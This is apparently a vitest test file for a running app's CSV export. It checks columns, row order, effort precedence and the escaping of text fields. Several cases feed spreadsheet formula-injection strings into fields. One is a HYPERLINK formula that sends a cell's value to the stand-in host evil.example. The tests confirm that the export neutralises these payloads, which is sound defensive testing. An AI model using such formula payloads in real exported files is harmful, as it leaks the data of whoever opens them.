import { checkRunRecord, summarize } from '@plansays/engine';
import type { Plan, RunSummary, SessionLog } from '@plansays/engine';
import { describe, expect, it, vi } from 'vitest';
import runJson from '../../test/fixtures/run.json';
import { fixturePlans } from '../../test/plans';
import type { ArchivedPlan } from '@plansays/training';
import { textFor } from '@plansays/text';
import type { Text } from '@plansays/text';
import { collectExport } from './collect';
import type { ExportSnapshot, Missing } from './collect';
import { csvChunks } from './csv';
import type { ExportContext } from './json';

const HEADER =
  'id,date,start,end,app,location,distance_m,moving_s,elapsed_s,avg_pace_s_per_km,avg_hr,max_hr,effort,session_name,ascent_m,descent_m';

const record = checkRunRecord(runJson);
const outdoor = (id: string, over: Partial<RunSummary> = {}): RunSummary => ({
  ...summarize(record),
  id,
  ...over,
});
const planned = summarize(record).planned as NonNullable<RunSummary['planned']>;
const stored = JSON.stringify(record.track);

const memoryStorage = () => ({
  getItem: () => null,
  setItem: () => true,
  removeItem: () => undefined,
  loaded: () => true,
});
const empty = collectExport(memoryStorage(), '2026-12-16' as never);

const withLog = (plan: Plan, log: readonly SessionLog[]): Plan => ({ ...plan, log });
const done = (runId: string, effort?: number): SessionLog => ({
  sessionId: 's',
  date: '2026-12-10' as never,
  status: 'done',
  runId,
  ...(effort === undefined ? {} : { effort }),
});

type Options = {
  runs: readonly RunSummary[];
  plan?: Plan;
  next?: Plan;
  past?: readonly Plan[];
  read?: (id: string) => Promise<string | undefined>;
  names?: Text;
};

async function write({ runs, plan, next, past = [], read, names = textFor('en') }: Options) {
  const found: Missing[] = [];
  const snapshot: ExportSnapshot = {
    ...empty,
    runs,
    training:
      plan === undefined
        ? null
        : {
            id: 'p',
            plan,
            history: [],
            fallback: false,
            goalDismissed: false,
            ...(next === undefined ? {} : { next: { id: 'n', plan: next, linedUp: false } }),
          },
    pastPlans: past.map((p, i): ArchivedPlan => ({
      id: `old-${i}`,
      plan: p,
      history: [],
      outcome: 'completed',
      archivedAt: '2026-12-01T00:00:00.000Z',
    })),
  };
  const context: ExportContext = {
    snapshot,
    tracks: { read: read ?? (async () => stored) },
    onMissing: (m) => found.push(m),
  };
  const chunks: string[] = [];
  for await (const chunk of csvChunks(context, names)) chunks.push(chunk);
  return { chunks, text: chunks.join(''), found };
}

const rows = (text: string) => text.replace(/^\uFEFF/, '').split('\r\n');
const cell = (text: string, column: string) => {
  const header = HEADER.split(',');
  return (rows(text)[1] ?? '').split(',')[header.indexOf(column)];
};

describe('csvChunks', () => {
  it('writes the header and one row per run, newest first', async () => {
    const newer = outdoor('run-b', {
      start: '2026-12-11T07:00:00.000Z',
      end: '2026-12-11T07:30:00.000Z',
      date: '2026-12-11' as never,
      effort: 4,
    });
    const older = Object.fromEntries(
      Object.entries({ ...outdoor('run-a'), hasTrack: false }).filter(
        ([key]) => key !== 'effort' && key !== 'planned',
      ),
    ) as RunSummary;
    const { chunks, text } = await write({ runs: [newer, older] });
    expect(chunks[0]?.startsWith('\uFEFF')).toBe(true);
    expect(text).toBe(
      `\uFEFF${HEADER}\r\n` +
        `run-b,2026-12-11,2026-12-11T07:00:00.000Z,2026-12-11T07:30:00.000Z,Workout,outdoor,5000,1650,1710,330,162,175,4,Split tempo,,\r\n` +
        `run-a,2026-12-10,2026-12-10T07:00:00.000Z,2026-12-10T07:28:30.000Z,Workout,outdoor,5000,1650,1710,330,,,,,,\r\n`,
    );
  });

  it('writes the metres climbed and descended, and leaves them empty without', async () => {
    const climbed = outdoor('r', { ascentM: 120.4, descentM: 118 });
    const { text } = await write({ runs: [climbed] });
    expect(rows(text)[1]).toMatch(/,120\.4,118$/);
    expect(cell(text, 'ascent_m')).toBe('120.4');
    expect(cell(text, 'descent_m')).toBe('118');
    const flat = { ...climbed };
    delete flat.ascentM;
    delete flat.descentM;
    expect(rows((await write({ runs: [flat] })).text)[1]).toMatch(/,Split tempo,,$/);
  });

  it('uses the effort typed in the plan over the Watch rating', async () => {
    const run = outdoor('r', { effort: 4 });
    const base = fixturePlans.benchmark;
    const effort = async (options: Omit<Options, 'runs'>) =>
      cell((await write({ runs: [run], ...options })).text, 'effort');
    expect(await effort({ plan: withLog(base, [done('r', 7)]) })).toBe('7');
    expect(await effort({ plan: withLog(base, [done('r')]) })).toBe('4');
    expect(await effort({ plan: withLog(base, []), past: [withLog(base, [done('r', 9)])] })).toBe(
      '9',
    );
    expect(
      await effort({
        plan: withLog(base, [done('r', 7)]),
        next: withLog(base, [done('r', 8)]),
      }),
    ).toBe('7');
  });

  it('leaves pace empty for a run without distance', async () => {
    const { text } = await write({ runs: [outdoor('r', { distanceM: 0 })] });
    expect(cell(text, 'avg_pace_s_per_km')).toBe('');
    expect(cell(text, 'distance_m')).toBe('0');
  });

  it('leaves heart rate empty without a track, and reports an unreadable one', async () => {
    const none = await write({ runs: [outdoor('r', { hasTrack: false })] });
    expect([cell(none.text, 'avg_hr'), cell(none.text, 'max_hr')]).toEqual(['', '']);
    expect(none.found).toEqual([]);

    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    const broken = await write({
      runs: [outdoor('r')],
      read: () => Promise.reject(new Error('secret track')),
    });
    warn.mockRestore();
    expect([cell(broken.text, 'avg_hr'), cell(broken.text, 'max_hr')]).toEqual(['', '']);
    expect(broken.found).toEqual([{ kind: 'track', id: 'r' }]);
  });

  it.each([
    ['=1+1', "'=1+1"],
    ['@x', "'@x"],
    ['a,b', '"a,b"'],
    ['say "hi"', '"say ""hi"""'],
    ['a\nb', '"a\nb"'],
    ['=a,b', `"'=a,b"`],
    ['X;=1+1;', `"X;'=1+1;"`],
    ['X; @a;-b', `"X; '@a;'-b"`],
    [' =1+1', " '=1+1"],
    ['X;"=1+1"', `"X;""'=1+1"""`],
    [' " "=1+1', `" "" ""'=1+1"`],
    ['\t=1', "'\t'=1"],
    ['A; B', '"A; B"'],
    ['a-b+c', 'a-b+c'],
  ])('keeps the name %j in one harmless cell', async (name, written) => {
    const run = outdoor('r', { planned });
    const { text } = await write({ runs: [run], names: { ...textFor('en'), runName: () => name } });
    expect(text.endsWith(`,${written},,\r\n`)).toBe(true);
  });

  it('guards the id and app text columns too', async () => {
    const run = outdoor('-1', { source: { bundleId: 'x', app: '+Run' } });
    const { text } = await write({ runs: [run] });
    expect(text).toContain("\r\n'-1,");
    expect(text).toContain(",'+Run,");
  });

  it.each([
    [
      'Jan 1 2026 10:00 (,"=HYPERLINK(""http://evil.example/?""&G2,""Open"")",)',
      `"Jan 1 2026 10:00 (,""=HYPERLINK(""""http://evil.example/?""""&G2,""""Open"""")"",)"`,
    ],
    ['=HYPERLINK("x") 1 Jan 2026 10:00', `"'=HYPERLINK(""x"") 1 Jan 2026 10:00"`],
  ])('keeps the start and end %j in one harmless cell', async (instant, written) => {
    const { text } = await write({ runs: [outdoor('r', { start: instant, end: instant })] });
    expect(rows(text)[1]).toContain(`r,2026-12-10,${written},${written},Workout,`);
  });

  it('writes only the header without runs', async () => {
    const { text } = await write({ runs: [] });
    expect(text).toBe(`\uFEFF${HEADER}\r\n`);
  });
});
